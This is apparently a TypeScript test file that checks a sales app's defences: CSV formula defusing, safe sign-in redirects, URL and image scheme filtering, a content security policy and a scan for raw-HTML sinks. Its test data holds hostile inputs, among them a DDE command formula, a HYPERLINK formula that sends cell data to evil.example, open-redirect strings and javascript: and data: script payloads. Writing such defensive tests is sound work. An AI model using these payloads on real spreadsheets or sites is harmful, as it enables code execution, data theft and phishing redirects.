// Phase 18: what other people type (names, notes, links) must never run as a
// formula in a spreadsheet, as a script in the app, or send someone elsewhere.
import test from 'node:test';
import assert from 'node:assert/strict';
import { readdirSync, readFileSync } from 'node:fs';
import { join } from 'node:path';
import { authPathFor, safeRedirectPath } from '../features/sales/walkUp';
import { supportersCsv } from '../features/sales/supporterCsv';
import type { BoothSupporter } from '../features/sales/supporterContracts';
import { contentSecurityPolicy } from '../lib/contentSecurityPolicy';
import { toCsv } from '../lib/csv';
import { isAcceptableQrisImage } from '../lib/qrisImage';
import { httpUrlOrNull } from '../lib/safeUrl';
import { isAcceptableSquareImageUrl } from '../lib/squareImage';
import { randomVoidPin } from '../lib/voidPin';

const FORMULAS = [
  "=CMD|'/C calc'!A0",
  '+1',
  '-2+3',
  '@SUM(A1:A9)',
  '=HYPERLINK("https://evil.example?x="&A1,"Open")',
  '\t=1+1',
  '\r=1+1',
];

/** Cells of one CSV line, the way a spreadsheet reads them. */
function readCells(line: string): string[] {
  return [...line.matchAll(/(?:^|,)(?:"((?:[^"]|"")*)"|([^,]*))/g)].map((m) => (m[1] ?? m[2]).replace(/""/g, '"'));
}

test('CSV: text that looks like a formula stays text, numbers stay numbers', () => {
  for (const formula of FORMULAS) {
    const cell = readCells(toCsv(['name'], [[formula]]).slice('name\n'.length))[0];
    assert.equal(cell, `'${formula}`);
  }
  assert.equal(toCsv(['a', 'b'], [['Miku', -5000]]), 'a,b\nMiku,-5000');
});

test('Top Supporters export: a formula as display name or perk note is defused', () => {
  const supporter: BoothSupporter = {
    ...({} as BoothSupporter),
    rank: 1,
    display_name: '=CMD|x',
    total_spend_idr: 75_000,
    transaction_count: 1,
    items_count: 2,
    last_visit_at: '2026-12-02T09:00:00Z',
    perk_claimed: true,
    perk_note: '@SUM(1+1)*cmd',
  };
  const [, line] = supportersCsv([supporter]).split('\n');
  assert.deepEqual(readCells(line), ['1', "'=CMD|x", '75000', '1', '2', '2026-12-02T09:00:00Z', 'yes', "'@SUM(1+1)*cmd"]);
});

test('after sign-in nobody is sent to another site', () => {
  for (const target of [
    '//evil.example',
    '/\\evil.example',
    '\\\\evil.example',
    'https://evil.example',
    'https:evil.example',
    'javascript:alert(1)',
    'data:text/html,<script>alert(1)</script>',
    '%2F%2Fevil.example',
    '%2F%5Cevil.example',
    '/\t/evil.example',
    '/%09/evil.example',
    '/%0a/evil.example',
    '%',
    ' ',
    null,
  ]) {
    assert.equal(safeRedirectPath(target), null, String(target));
  }
  const back = new URLSearchParams(authPathFor('/claim/abc?x=1').split('?')[1]).get('redirect');
  assert.equal(safeRedirectPath(back), '/claim/abc?x=1');
});

test('only web addresses are opened', () => {
  for (const url of ['javascript:alert(1)', ' JavaScript:alert(1)', 'java\nscript:alert(1)', 'data:text/html,x', 'file:///etc/passwd', 'blob:x', '/path', '', null]) {
    assert.equal(httpUrlOrNull(url), null, String(url));
  }
  assert.equal(httpUrlOrNull('https://id.example/authorize?a=1'), 'https://id.example/authorize?a=1');
});

test('uploaded pictures are pictures, not pages or links to another site', () => {
  const bad = ['javascript:alert(1)', 'data:text/html;base64,PGgxPg==', '//tracker.example/x.png', '/\\tracker.example/x.png'];
  for (const url of bad) {
    assert.equal(isAcceptableSquareImageUrl(url), false, url);
    assert.equal(isAcceptableQrisImage(url), false, url);
  }
  assert.equal(isAcceptableSquareImageUrl('https://tracker.example/x.png'), false);
});

test('the content policy allows no foreign, inline or eval script', () => {
  const policy = contentSecurityPolicy({
    apiBaseUrl: 'https://api.example.com/base',
    inlineScriptHashes: ['sha256-abc='],
  });
  const directives = new Map(policy.split('; ').map((d) => [d.split(' ')[0], d.split(' ').slice(1)] as const));
  assert.deepEqual(directives.get('script-src'), ["'self'", "'wasm-unsafe-eval'", "'sha256-abc='"]);
  assert.deepEqual(directives.get('default-src'), ["'self'"]);
  assert.deepEqual(directives.get('object-src'), ["'none'"]);
  assert.deepEqual(directives.get('base-uri'), ["'none'"]);
  assert.ok(directives.get('connect-src')?.includes('https://api.example.com'));
  assert.ok(!directives.get('connect-src')?.includes('https:'));
  assert.doesNotMatch(policy, /(^|\s)\*(\s|;|$)/);
  // Demo Mode has no API address; a broken one stops the build.
  assert.doesNotMatch(contentSecurityPolicy({ apiBaseUrl: '', inlineScriptHashes: [] }), /undefined|null/);
  assert.throws(() => contentSecurityPolicy({ apiBaseUrl: 'api.example.com', inlineScriptHashes: [] }));
  assert.throws(() => contentSecurityPolicy({ apiBaseUrl: 'javascript:alert(1)', inlineScriptHashes: [] }));
});

test('new events start with their own Void PIN', () => {
  const pins = new Set(Array.from({ length: 50 }, randomVoidPin));
  assert.ok(pins.size > 45);
  for (const pin of pins) assert.match(pin, /^\d{6}$/);
});

test('no component writes raw HTML', () => {
  const files = readdirSync('src', { recursive: true, encoding: 'utf8' }).filter((f) => /(?<!\.test)\.tsx?$/.test(f));
  assert.ok(files.length > 100);
  for (const file of files) {
    const source = readFileSync(join('src', file), 'utf8');
    assert.doesNotMatch(source, /dangerouslySetInnerHTML|\.(inner|outer)HTML\s*=|insertAdjacentHTML|document\.write\(|\beval\((?!\))|new Function\(/, file);
  }
});
